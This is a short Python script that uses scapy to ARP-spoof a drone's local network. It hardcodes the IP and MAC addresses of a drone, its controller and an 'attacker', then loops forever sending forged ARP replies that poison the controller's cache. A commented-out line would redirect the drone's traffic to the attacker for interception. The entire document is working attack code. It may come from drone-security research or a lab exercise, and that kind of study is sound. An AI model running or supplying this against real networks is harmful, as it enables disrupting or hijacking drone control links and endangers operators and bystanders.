from scapy.all import ARP, sendp, Ether
import time

drone_ip = '192.168.0.100'
drone_mac = '34:D2:62:FE:2B:57'

controller_ip = '192.168.0.103'
controller_mac = '00:C0:CA:99:66:61'

attacker_ip = '192.168.0.101'
attacker_mac = '54:14:F3:40:D1:7A'


def spoof_arp(target_ip, target_mac, fake_ip, sender_mac):
    arp_packet = ARP(op=2, psrc=fake_ip, hwdst=target_mac, pdst=target_ip, hwsrc=sender_mac)
    sendp(Ether(dst=target_mac) / arp_packet, verbose=False)


try:
    print('Starting spoofing...')
    while True:
        spoof_arp(controller_ip, controller_mac, drone_ip, controller_mac)
        # spoof_arp(drone_ip, drone_mac, controller_ip, attacker_mac)

        time.sleep(1)


except KeyboardInterrupt:
    print('Stopping.')
